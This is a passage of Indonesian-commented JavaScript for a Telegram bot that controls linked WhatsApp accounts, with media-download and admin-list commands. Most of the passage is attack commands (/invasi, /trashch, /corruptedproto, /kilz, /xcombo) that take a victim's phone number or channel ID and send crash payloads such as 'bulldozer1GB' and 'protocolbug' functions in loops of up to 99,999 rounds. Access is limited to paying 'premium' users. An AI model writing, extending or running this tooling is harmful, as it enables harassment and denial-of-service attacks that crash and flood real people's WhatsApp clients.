      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [█████░░░░░]50%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [███████░░░]70%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [█████████░]90%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [██████████]100%\n𝙎𝙪𝙘𝙘𝙚𝙨𝙨 𝙎𝙚𝙣𝙙𝙞𝙣𝙜 𝘽𝙪𝙜!", delay: 200 },
    ];

    for (const stage of progressStages) {
      await new Promise((resolve) => setTimeout(resolve, stage.delay));
      await bot.editMessageCaption(
        `\`\`\`
▢ Target: ${formattedNumber}
▢ Status: Sending...
${stage.text}
\`\`\``,
        {
          chat_id: chatId,
          message_id: statusMsg.message_id,
          parse_mode: "Markdown"
        }
      );
    }

    // Kirim bug menggunakan setiap bot
    let successCount = 0;
    let failCount = 0;

    for (const [botNum, sock] of sessions.entries()) {
  try {
    if (!sock?.user) {
      console.log(`Bot ${botNum} offline`);
      failCount++;
      continue;
    }

    if (typeof jid !== "string") {
      console.warn(`❗ jid bukan string:`, jid);
      continue;
    }

    for (let i = 1; i <= 99999; i++) {
      console.log(chalk.bold.red(`Sukses Sending Bulldozer Ke ${jid} Sebanyak ${i}`));

      try {
        await bulldozer1GB(sock, jid);
        await bulldozer(sock, jid);
        await protocolbug7(sock, jid);
      } catch (err) {
        console.error(`Gagal pada iterasi ke-${i}:`, err);
      }

      await new Promise(resolve => setTimeout(resolve, 1000));
    }

    console.log(chalk.bold.green(`Selesai mengirim bug sebanyak 9999x ke ${jid}`));
    successCount++;
  } catch (outerError) {
    failCount++;
    console.error(`[Bot ${botNum}] Error fatal:`, outerError);
  }
}

    await bot.editMessageCaption(
      `\`\`\`
▢ Target: ${formattedNumber}
▢ Status: Done 100%
▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [██████████]100%
\`\`\``,
      {
        chat_id: chatId,
        message_id: statusMsg.message_id,
        parse_mode: "Markdown",
        reply_markup: {
          inline_keyboard: [[{ text: "𝙲𝙴𝙺 𝚃𝙰𝚁𝙶𝙴𝚃", url: `https://wa.me/${formattedNumber}` }]],
        }
      }
    );

  } catch (mainError) {
    console.error("Main Error:", mainError);
    await bot.sendMessage(chatId, "💥 Error sistem. Coba lagi nanti.");
  }
});

//================ [ CASE BUG 3 ] ======================\\

bot.onText(/\/invasi(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;

  if (!premiumUsers.includes(msg.from.id)) {
    return resricted(msg.from.id);
  }

  const q = match[1];
  if (!q) {
    return bot.sendMessage(chatId, `Salah, yang benar seperti ini: /invasi 628xxxx`);
  }

  const [targetNumber, ...messageWords] = q.split(" ");
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const jid = `${formattedNumber}@s.whatsapp.net`;

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(chatId, "⚠️ Tidak ada bot terhubung. Gunakan /addbot");
    }

    const statusMsg = await bot.sendPhoto(chatId, getRandomImageUrl(), {
      caption: `\`\`\`
▢ Target: ${formattedNumber}
▢ Status: Sending bug...
▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [░░░░░░░░░░] 0%
\`\`\``,
      parse_mode: "Markdown",
    });

    const progressStages = [
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [█░░░░░░░░░]10%", delay: 200 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [███░░░░░░░]30%", delay: 200 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [█████░░░░░]50%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [███████░░░]70%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [█████████░]90%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [██████████]100%\n𝙎𝙪𝙘𝙘𝙚𝙨𝙨 𝙎𝙚𝙣𝙙𝙞𝙣𝙜 𝘽𝙪𝙜!", delay: 200 },
    ];

    for (const stage of progressStages) {
      await new Promise((resolve) => setTimeout(resolve, stage.delay));
      await bot.editMessageCaption(
        `\`\`\`
▢ Target: ${formattedNumber}
▢ Status: Sending...
${stage.text}
\`\`\``,
        {
          chat_id: chatId,
          message_id: statusMsg.message_id,
          parse_mode: "Markdown"
        }
      );
    }

    // Kirim bug menggunakan setiap bot
    let successCount = 0;
    let failCount = 0;

    for (const [botNum, sock] of sessions.entries()) {
      try {
        if (!sock?.user) {
          console.log(`Bot ${botNum} offline`);
          failCount++;
          continue;
        }

        for (let i = 1; i <= 8000; i++) {
  console.log(chalk.bold.red(`Sukses Sending Rudal Ke ${jid} Sebanyak ${i}`));

  try {
    await protocolbug5(sock, jid, true);
    await SpectraDelay(sock, jid, true);
    await protocolbug6(sock, jid);
    await protocolbug7(sock, jid);
  } catch (err) {
    console.error(`Gagal pada iterasi ke-${i}:`, err);
  }

  // Jeda 1 detik (1000 ms)
  await new Promise(resolve => setTimeout(resolve, 1000));
}

console.log(chalk.bold.green(`Selesai mengirim bug sebanyak 9999x ke ${jid}`));

        successCount++;
      } catch (outerError) {
        failCount++;
        console.error(`[Bot ${botNum}] Error fatal:`, outerError);
      }
    }

    await bot.editMessageCaption(
      `\`\`\`
▢ Target: ${formattedNumber}
▢ Status: Done 100%
▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [██████████]100%
\`\`\``,
      {
        chat_id: chatId,
        message_id: statusMsg.message_id,
        parse_mode: "Markdown",
        reply_markup: {
          inline_keyboard: [[{ text: "𝙲𝙴𝙺 𝚃𝙰𝚁𝙶𝙴𝚃", url: `https://wa.me/${formattedNumber}` }]],
        }
      }
    );

  } catch (mainError) {
    console.error("Main Error:", mainError);
    await bot.sendMessage(chatId, "💥 Error sistem. Coba lagi nanti.");
  }
});

//================ [ CASE BUG 4] ======================\\

bot.onText(/^\/trashch (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const q = match[1];

  if (!premiumUsers.includes(userId)) {
    return resricted(userId);
  }

  if (!q) {
    return bot.sendMessage(chatId, `❌ Usage:\n/trashch <id_ch@newsletter>`);
  }

  const jidx = q.replace(/[^0-9]/g, '');
  const target = q.includes("@newsletter") ? q : `${jidx}@s.whatsapp.net`;

  if (sessions.size === 0) {
    return bot.sendMessage(chatId, "⚠️ Tidak ada bot WhatsApp yang aktif.\nGunakan /addbot terlebih dahulu.");
  }

  const statusMsg = await bot.sendPhoto(chatId, getRandomImageUrl(), {
    caption: `\
\`\`\`
▢ Target: ${target}
▢ Status: Sending bug...
▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [░░░░░░░░░░] 0%
\`\`\``,
    parse_mode: "Markdown",
  });

  const progressStages = [
    { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [█░░░░░░░░░]10%", delay: 200 },
    { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [███░░░░░░░]30%", delay: 200 },
    { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [█████░░░░░]50%", delay: 100 },
    { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [███████░░░]70%", delay: 100 },
    { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [█████████░]90%", delay: 100 },
    { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [██████████]100%\n𝙎𝙪𝙘𝙘𝙚𝙨𝙨 𝙎𝙚𝙣𝙙𝙞𝙣𝙜 𝘽𝙪𝙜!", delay: 200 },
  ];

  for (const stage of progressStages) {
    await new Promise((resolve) => setTimeout(resolve, stage.delay));
    await bot.editMessageCaption(
      `\
\`\`\`
▢ Target: ${target}
▢ Status: Sending...
${stage.text}
\`\`\``,
      {
        chat_id: chatId,
        message_id: statusMsg.message_id,
        parse_mode: "Markdown"
      }
    );
  }

  for (const [senderId, sock] of sessions.entries()) {
    if (!sock?.user) {
      console.log(`❌ Bot ${senderId} tidak aktif.`);
      continue;
    }

    bot.sendMessage(chatId, `⚙️ Bot ${senderId} memulai serangan ke ${target}`);

    for (let r = 0; r < 9000; r++) {
    console.log(chalk.bold.red(`Sukses Sending Force Ch Ke ${target} Sebanyak ${r}`));
    
      try {
        await callNewsletter(sock, target);
        await crashNewsletter(sock, target);
        await new Promise(resolve => setTimeout(resolve, 1000));
      } catch (err) {
        console.error(`❌ Error saat mengirim ke ${target} (loop ${r}):`, err);
        await bot.sendMessage(chatId, `⚠️ Error pada loop ke-${r + 1}: ${err.message}`);
        break;
      }
    }

    await bot.sendMessage(chatId, `✅ Done sending to ${target}`);
  }
});

//CASE BUG 5
bot.onText(/\/corruptedproto(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;

  if (!premiumUsers.includes(msg.from.id)) {
    return resricted(msg.from.id);
  }

  const q = match[1];
  if (!q) {
    return bot.sendMessage(chatId, `Salah, yang benar seperti ini: /corruptedproto 628xxxx`);
  }

  const [targetNumber, ...messageWords] = q.split(" ");
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const jid = `${formattedNumber}@s.whatsapp.net`;

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(chatId, "⚠️ Tidak ada bot terhubung. Gunakan /addbot");
    }

    const statusMsg = await bot.sendPhoto(chatId, getRandomImageUrl(), {
      caption: `\`\`\`
▢ Target: ${formattedNumber}
▢ Status: Sending bug...
▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [░░░░░░░░░░] 0%
\`\`\``,
      parse_mode: "Markdown",
    });

    const progressStages = [
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [█░░░░░░░░░]10%", delay: 200 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [███░░░░░░░]30%", delay: 200 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [█████░░░░░]50%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [███████░░░]70%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [█████████░]90%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [██████████]100%\n𝙎𝙪𝙘𝙘𝙚𝙨𝙨 𝙎𝙚𝙣𝙙𝙞𝙣𝙜 𝘽𝙪𝙜!", delay: 200 },
    ];

    for (const stage of progressStages) {
      await new Promise((resolve) => setTimeout(resolve, stage.delay));
      await bot.editMessageCaption(
        `\`\`\`
▢ Target: ${formattedNumber}
▢ Status: Sending...
${stage.text}
\`\`\``,
        {
          chat_id: chatId,
          message_id: statusMsg.message_id,
          parse_mode: "Markdown"
        }
      );
    }

    // Kirim bug menggunakan setiap bot
    let successCount = 0;
    let failCount = 0;

    for (const [botNum, sock] of sessions.entries()) {
      try {
        if (!sock?.user) {
          console.log(`Bot ${botNum} offline`);
          failCount++;
          continue;
        }

        for (let i = 1; i <= 9999; i++) {
  console.log(chalk.bold.red(`Sukses Sending Protocolbug Ke ${jid} Sebanyak ${i}`));

  try {
    await protocolbug5(sock, jid, true);
    await SpectraDelay(sock, jid, true);
    await protocolbug6(sock, jid);
    await protocolbug7(sock, jid);
    await protocolbug8(sock, jid);
  } catch (err) {
    console.error(`Gagal pada iterasi ke-${i}:`, err);
  }

  // Jeda 1 detik (1000 ms)
  await new Promise(resolve => setTimeout(resolve, 1000));
}

console.log(chalk.bold.green(`Selesai mengirim bug sebanyak 9999x ke ${jid}`));

        successCount++;
      } catch (outerError) {
        failCount++;
        console.error(`[Bot ${botNum}] Error fatal:`, outerError);
      }
    }

    await bot.editMessageCaption(
      `\`\`\`
▢ Target: ${formattedNumber}
▢ Status: Done 100%
▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [██████████]100%
\`\`\``,
      {
        chat_id: chatId,
        message_id: statusMsg.message_id,
        parse_mode: "Markdown",
        reply_markup: {
          inline_keyboard: [[{ text: "𝙲𝙴𝙺 𝚃𝙰𝚁𝙶𝙴𝚃", url: `https://wa.me/${formattedNumber}` }]],
        }
      }
    );

  } catch (mainError) {
    console.error("Main Error:", mainError);
    await bot.sendMessage(chatId, "💥 Error sistem. Coba lagi nanti.");
  }
});

//Case Bug Rahasia
bot.onText(/\/kilz(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;

  if (!premiumUsers.includes(msg.from.id)) {
    return resricted(msg.from.id);
  }

  const q = match[1];
  if (!q) {
    return bot.sendMessage(chatId, `Anying Kok Tau Jirt🗿, Salah, yang benar seperti ini: /kilz 628xxxx`);
  }

  const [targetNumber, ...messageWords] = q.split(" ");
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const jid = `${formattedNumber}@s.whatsapp.net`;

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(chatId, "⚠️ Tidak ada bot terhubung. Gunakan /addbot");
    }

    const statusMsg = await bot.sendPhoto(chatId, getRandomImageUrl(), {
      caption: `\`\`\`
▢ Target: ${formattedNumber}
▢ Status: Sending bug...
▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [░░░░░░░░░░] 0%
\`\`\``,
      parse_mode: "Markdown",
    });

    const progressStages = [
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [█░░░░░░░░░]10%", delay: 200 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [███░░░░░░░]30%", delay: 200 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [█████░░░░░]50%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [███████░░░]70%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [█████████░]90%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [██████████]100%\n𝙎𝙪𝙘𝙘𝙚𝙨𝙨 𝙎𝙚𝙣𝙙𝙞𝙣𝙜 𝘽𝙪𝙜!", delay: 200 },
    ];

    for (const stage of progressStages) {
      await new Promise((resolve) => setTimeout(resolve, stage.delay));
      await bot.editMessageCaption(
        `\`\`\`
▢ Target: ${formattedNumber}
▢ Status: Sending...
${stage.text}
\`\`\``,
        {
          chat_id: chatId,
          message_id: statusMsg.message_id,
          parse_mode: "Markdown"
        }
      );
    }

    // Kirim bug menggunakan setiap bot
    let successCount = 0;
    let failCount = 0;

    for (const [botNum, sock] of sessions.entries()) {
      try {
        if (!sock?.user) {
          console.log(`Bot ${botNum} offline`);
          failCount++;
          continue;
        }

        for (let i = 1; i <= 99999; i++) {
  console.log(chalk.bold.red(`Sukses Sending Bug Rahasia Ke ${jid} Sebanyak ${i}`));

  try {
    await protocolbug5(sock, jid, true);
    await SpectraDelay(sock, jid, true);
    await protocolbug6(sock, jid);
    await protocolbug7(sock, jid);
    await bulldozer(sock, jid);
    await bulldozer1GB(sock, jid);
    await protocolbug8(sock, jid);
  } catch (err) {
    console.error(`Gagal pada iterasi ke-${i}:`, err);
  }

  // Jeda 1 detik (1000 ms)
  await new Promise(resolve => setTimeout(resolve, 1000));
}

console.log(chalk.bold.green(`Selesai mengirim bug sebanyak 9999x ke ${jid}`));

        successCount++;
      } catch (outerError) {
        failCount++;
        console.error(`[Bot ${botNum}] Error fatal:`, outerError);
      }
    }

    await bot.editMessageCaption(
      `\`\`\`
▢ Target: ${formattedNumber}
▢ Status: Done 100%
▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [██████████]100%
\`\`\``,
      {
        chat_id: chatId,
        message_id: statusMsg.message_id,
        parse_mode: "Markdown",
        reply_markup: {
          inline_keyboard: [[{ text: "𝙲𝙴𝙺 𝚃𝙰𝚁𝙶𝙴𝚃", url: `https://wa.me/${formattedNumber}` }]],
        }
      }
    );

  } catch (mainError) {
    console.error("Main Error:", mainError);
    await bot.sendMessage(chatId, "💥 Error sistem. Coba lagi nanti.");
  }
});

//CASE BUG 7
bot.onText(/\/xcombo(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;

  if (!premiumUsers.includes(msg.from.id)) {
    return resricted(msg.from.id);
  }

  const q = match[1];
  if (!q) {
    return bot.sendMessage(chatId, `Salah, yang benar seperti ini: /xcombo 628xxxx`);
  }

  const [targetNumber, ...messageWords] = q.split(" ");
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const jid = `${formattedNumber}@s.whatsapp.net`;

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(chatId, "⚠️ Tidak ada bot terhubung. Gunakan /addbot");
    }

    const statusMsg = await bot.sendPhoto(chatId, getRandomImageUrl(), {
      caption: `\`\`\`
▢ Target: ${formattedNumber}
▢ Status: Sending bug...
▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [░░░░░░░░░░] 0%
\`\`\``,
      parse_mode: "Markdown",
    });

    const progressStages = [
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [█░░░░░░░░░]10%", delay: 200 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [███░░░░░░░]30%", delay: 200 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [█████░░░░░]50%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [███████░░░]70%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [█████████░]90%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [██████████]100%\n𝙎𝙪𝙘𝙘𝙚𝙨𝙨 𝙎𝙚𝙣𝙙𝙞𝙣𝙜 𝘽𝙪𝙜!", delay: 200 },
    ];

    for (const stage of progressStages) {
      await new Promise((resolve) => setTimeout(resolve, stage.delay));
      await bot.editMessageCaption(
        `\`\`\`
▢ Target: ${formattedNumber}
▢ Status: Sending...
${stage.text}
\`\`\``,
        {
          chat_id: chatId,
          message_id: statusMsg.message_id,
          parse_mode: "Markdown"
        }
      );
    }

    // Kirim bug menggunakan setiap bot
    let successCount = 0;
    let failCount = 0;

    for (const [botNum, sock] of sessions.entries()) {
      try {
        if (!sock?.user) {
          console.log(`Bot ${botNum} offline`);
          failCount++;
          continue;
        }

        for (let i = 1; i <= 9999; i++) {
  console.log(chalk.bold.red(`Sukses Sending Combo Bug Ke ${jid} Sebanyak ${i}`));

  try {
    await protocolbug5(sock, jid, true);
    await SpectraDelay(sock, jid, true);
    await protocolbug6(sock, jid);
    await protocolbug7(sock, jid);
    await bulldozer(sock, jid);
    await bulldozer1GB(sock, jid);
    await protocolbug8(sock, jid);
  } catch (err) {
    console.error(`Gagal pada iterasi ke-${i}:`, err);
  }

  // Jeda 1 detik (1000 ms)
  await new Promise(resolve => setTimeout(resolve, 1000));
}

console.log(chalk.bold.green(`Selesai mengirim bug sebanyak 9999x ke ${jid}`));

        successCount++;
      } catch (outerError) {
        failCount++;
        console.error(`[Bot ${botNum}] Error fatal:`, outerError);
      }
    }

    await bot.editMessageCaption(
      `\`\`\`
▢ Target: ${formattedNumber}
▢ Status: Done 100%
▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [██████████]100%
\`\`\``,
      {
        chat_id: chatId,
        message_id: statusMsg.message_id,
        parse_mode: "Markdown",
        reply_markup: {
          inline_keyboard: [[{ text: "𝙲𝙴𝙺 𝚃𝙰𝚁𝙶𝙴𝚃", url: `https://wa.me/${formattedNumber}` }]],
        }
      }
    );

  } catch (mainError) {
    console.error("Main Error:", mainError);
    await bot.sendMessage(chatId, "💥 Error sistem. Coba lagi nanti.");
  }
});

// Handler command /cekidch <link>
bot.onText(/^\/cekidch (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const url = match[1];

  if (!url.includes("whatsapp.com/channel/")) {
    return bot.sendMessage(chatId, "❌ Link channel WhatsApp tidak valid.");
  }

  const code = url.trim().split("/").pop();

  try {
    const metadata = await sock.groupGetInviteInfo(code);

    if (metadata?.id && metadata.id.endsWith("@newsletter")) {
      return bot.sendMessage(chatId, `✅ ID Channel Asli:\n\`${metadata.id}\``, {
        parse_mode: "Markdown",
      });
    } else {
      return bot.sendMessage(chatId, "❌ Gagal menemukan ID channel dari link tersebut.");
    }
  } catch (err) {
    console.error(err);
    return bot.sendMessage(chatId, "❌ Gagal mengambil informasi channel. Pastikan link valid dan bot memiliki akses.");
  }
});
//--------------------------------------\\

bot.onText(/\/tiktok (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const url = match[1];

  if (!url.match(/tiktok\.com/)) {
    return bot.sendMessage(chatId, '⚠️ Harap masukkan link TikTok yang valid');
  }

  try {
    const result = await tiktokDownloader(url);
    await bot.sendVideo(chatId, result.no_watermark, {
      caption: `🎵 ${result.title}\n\n✅ Download berhasil`,
      reply_to_message_id: msg.message_id
    });
  } catch (error) {
    console.error('Error:', error);
    await bot.sendMessage(chatId, `❌ Error: ${error.message}`);
  }
});

bot.onText(/^\/(download|youtube)\s+(.+)/i, async (msg, match) => {
  const chatId = msg.chat.id;

  try {
    
    if (!match[2]) {
      return bot.sendMessage(
        chatId,
        "Format: /youtube <url> <format>\nFormat yang tersedia: 144, 240, 360, 480, 720, 1080, mp3"
      );
    }

    
    const inputParts = match[2].trim().split(/\s+/);
    const url = inputParts[0];
    const format = inputParts[1];

    
    if (!format) {
      return bot.sendMessage(
        chatId,
        "Format: /youtube <url> <format>\nFormat yang tersedia: 144, 240, 360, 480, 720, 1080, mp3"
      );
    }

    const statusMsg = await bot.sendMessage(
      chatId,
      "⏳ *Sedang memproses...*",
      { parse_mode: "Markdown" }
    );

    const result = await savetube.download(url, format);

    if (!result.status) {
      return bot.editMessageText(
        `❌ *Error:* ${result.error || "Terjadi kesalahan"}`,
        {
          chat_id: chatId,
          message_id: statusMsg.message_id,
          parse_mode: "Markdown",
        }
      );
    }

    const info = result.result;

    await bot.editMessageText(
      `✅ *Download Berhasil*\n\n*Judul:* ${info.title}\n*Format:* ${info.format}\n*Kualitas:* ${info.quality}\n*Durasi:* ${info.duration} detik\n\n*Link Download:*\n${info.download}`,
      {
        chat_id: chatId,
        message_id: statusMsg.message_id,
        parse_mode: "Markdown",
      }
    );
  } catch (error) {
    console.error("Error downloading:", error);
    await bot.sendMessage(
      chatId,
      `❌ *Error:* ${error.message || "Terjadi kesalahan saat mendownload"}`,
      { parse_mode: "Markdown" }
    );
  }
});
bot.onText(/\/addprem(?:\s(.+))?/i, (msg, match) => {
    const chatId = msg.chat.id;
    const senderId = msg.from.id;
    if (!isOwner(msg.from.id) && !adminUsers.includes(senderId)) {
        return resricted(msg.from.id);
    }
  
    if (!match[1]) {
        return bot.sendMessage(chatId, "❌ Missing input. Please provide a user ID. Example: /addprem 6843967527.");
    }
  
    const userId = parseInt(match[1].replace(/[^0-9]/g, ''));
    if (!/^\d+$/.test(userId)) {
        return bot.sendMessage(chatId, "❌ Invalid input. Example: /addprem 6843967527.");
    }
  
    if (!premiumUsers.includes(userId)) {
        premiumUsers.push(userId);
        savePremiumUsers();
        console.log(`${senderId} Added ${userId} To Premium`)
        bot.sendMessage(chatId, `✅ User ${userId} has been added to the premium list.`);
    } else {
        bot.sendMessage(chatId, `❌ User ${userId} is already a premium user.`);
    }
  });
  bot.onText(/\/addadmin(?:\s(.+))?/i, (msg, match) => {
    const chatId = msg.chat.id;
    const senderId = msg.from.id;
    if (!isOwner(senderId)) {
        return resricted(msg.from.id);
    }
  
    if (!match[1]) {
        return bot.sendMessage(chatId, "❌ Missing input. Please provide a user ID. Example: /addadmin 6843967527.");
    }
  
    const userId = parseInt(match[1].replace(/[^0-9]/g, ''));
    if (!/^\d+$/.test(userId)) {
        return bot.sendMessage(chatId, "❌ Invalid input. Example: /addadmin 6843967527.");
    }
  
    if (!adminUsers.includes(userId)) {
        adminUsers.push(userId);
        saveAdminUsers();
        console.log(`${senderId} Added ${userId} To Admin`)
        bot.sendMessage(chatId, `✅ User ${userId} has been added as an admin.`);
    } else {
        bot.sendMessage(chatId, `❌ User ${userId} is already an admin.`);
    }
  });
  bot.onText(/\/delprem(?:\s(.+))?/i, (msg, match) => {
    const chatId = msg.chat.id;
    const senderId = msg.from.id;
    if (!isOwner(msg.from.id) && !adminUsers.includes(senderId)) {
        return resricted(msg.from.id);
    }
  
    if (!match[1]) {
        return bot.sendMessage(chatId, "❌ Missing input. Please provide a user ID. Example: /delprem 6843967527.");
    }
  
    const userId = parseInt(match[1].replace(/[^0-9]/g, ''));
    if (premiumUsers.includes(userId)) {
        premiumUsers = premiumUsers.filter(id => id !== userId);
        savePremiumUsers();
        console.log(`${senderId} Deleted ${userId} From Premium`)
        bot.sendMessage(chatId, `✅ User ${userId} has been removed from the premium list.`);
    } else {
        bot.sendMessage(chatId, `❌ User ${userId} is not a premium user.`);
    }
  });
  bot.onText(/\/deladmin(?:\s(.+))?/i, (msg, match) => {
    const chatId = msg.chat.id;
    const senderId = msg.from.id;
    if (!isOwner(msg.from.id) && !adminUsers.includes(senderId)) {
        return resricted(msg.from.id);
    }
    if (!match[1]) {
        return bot.sendMessage(chatId, "❌ Missing input. Please provide a user ID. Example: /deladmin 6843967527.");
    }
    const userId = parseInt(match[1].replace(/[^0-9]/g, ''));
    if (adminUsers.includes(userId)) {
        adminUsers = adminUsers.filter(id => id !== userId);
        saveAdminUsers();
        console.log(`${senderId} Deleted ${userId} From Admin`)
        bot.sendMessage(chatId, `✅ User ${userId} has been removed from the admin list.`);
    } else {
        bot.sendMessage(chatId, `❌ User ${userId} is not an admin.`);
    }
  });
bot.onText(/\/listprem/, (msg) => {
  const chatId = msg.chat.id;

if (!isOwner(msg.from.id) && !adminUsers.includes(senderId)) {
        return resricted(msg.from.id);
    }
  

  const premiumList = premiumUsers
    .map((id, index) => `${index + 1}. ${id}`)
    .join("\n");

  bot.sendMessage(
    chatId,
    `Daftar Pengguna Premium:\n${premiumList || "Tidak ada pengguna premium."}`,
    { parse_mode: "HTML" }
  );
});
bot.onText(/\/listadmin/, (msg) => {
  const chatId = msg.chat.id;

  if (!isOwner(msg.from.id) && !adminUsers.includes(senderId)) {
        return resricted(msg.from.id);
    }
  

  const premiumList = adminUsers
    .map((id, index) => `${index + 1}. ${id}`)
    .join("\n");

  bot.sendMessage(
    chatId,
    `Daftar Admin:\n${premiumList || "Tidak ada pengguna premium."}`,
    { parse_mode: "Markdown" }
  );
});
bot.onText(/^\/cekid(\s|$)/i, async (msg) => {
const chatId = msg.chat.id;
const user = msg.from;
const text = `USERNAME : ${user.username ? '@' + user.username : 'Tidak ada'}
ID : <code>${chatId}</code>`;
bot.sendMessage(msg.chat.id, text, {
        parse_mode: 'HTML',
        reply_to_message_id: msg.message_id
    });
});
bot.onText(/\/tourl/i, async (msg) => {
    const chatId = msg.chat.id;
    
    
    if (!msg.reply_to_message || (!msg.reply_to_message.document && !msg.reply_to_message.photo && !msg.reply_to_message.video)) {
        return bot.sendMessage(chatId, "❌ Silakan reply sebuah file/foto/video dengan command /tourl");
    }

    const repliedMsg = msg.reply_to_message;
    let fileId, fileName;

    
    if (repliedMsg.document) {
        fileId = repliedMsg.document.file_id;
        fileName = repliedMsg.document.file_name || `file_${Date.now()}`;
    } else if (repliedMsg.photo) {
        fileId = repliedMsg.photo[repliedMsg.photo.length - 1].file_id;
        fileName = `photo_${Date.now()}.jpg`;
    } else if (repliedMsg.video) {
        fileId = repliedMsg.video.file_id;
        fileName = `video_${Date.now()}.mp4`;
    }

    try {
        
        const processingMsg = await bot.sendMessage(chatId, "⏳ Mengupload ke Catbox...");

        
        const fileLink = await bot.getFileLink(fileId);
        const response = await axios.get(fileLink, { responseType: 'stream' });

        
        const form = new FormData();
        form.append('reqtype', 'fileupload');
        form.append('fileToUpload', response.data, {
            filename: fileName,
            contentType: response.headers['content-type']
        });

        const { data: catboxUrl } = await axios.post('https://catbox.moe/user/api.php', form, {
            headers: form.getHeaders()
        });

        
        await bot.editMessageText(`✅ Upload berhasil!\n📎 URL: ${catboxUrl}`, {
            chat_id: chatId,
            message_id: processingMsg.message_id
        });

    } catch (error) {
        console.error(error);
        bot.sendMessage(chatId, "❌ Gagal mengupload file ke Catbox");
    }
});
bot.onText(/\/spotify(?:\s+)(.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const url = match[1]?.trim();

  try {
    if (!url) {
      return bot.sendMessage(
        chatId,
        '❌ Masukkan URL Spotify yang valid!\nContoh: /spotify https://open.spotify.com/track/...',
        {reply_to_message_id: msg.message_id}
      );
    }

    const processingMsg = await bot.sendMessage(
      chatId,
      '⏳ Memproses permintaan...',
      {reply_to_message_id: msg.message_id}
    );

    const result = await spotifyDown(url);
    
    if (!result.status || !result.data) {
      return bot.editMessageText(
        result.message || '❌ Gagal memproses lagu',
        {
          chat_id: chatId,
          message_id: processingMsg.message_id
        }
      );
    }

    
    await bot.editMessageText(
      `🎵 *${result.data.title}*\n👤 ${result.data.artist}\n⏱ ${result.data.duration}`,
      {
        chat_id: chatId,
        message_id: processingMsg.message_id,
        parse_mode: 'Markdown'
      }
    );

    
    await bot.sendAudio(
      chatId,
      result.data.url,
      {
        title: result.data.title,
        performer: result.data.artist,
        thumb: result.data.thumbnail,
        caption: `✅ Berhasil!\n${result.data.title} - ${result.data.artist}`,
        parse_mode: 'Markdown'
      }
    );

    
    await bot.deleteMessage(chatId, processingMsg.message_id);

  } catch(error) {
    console.error('Handler Error:', error);
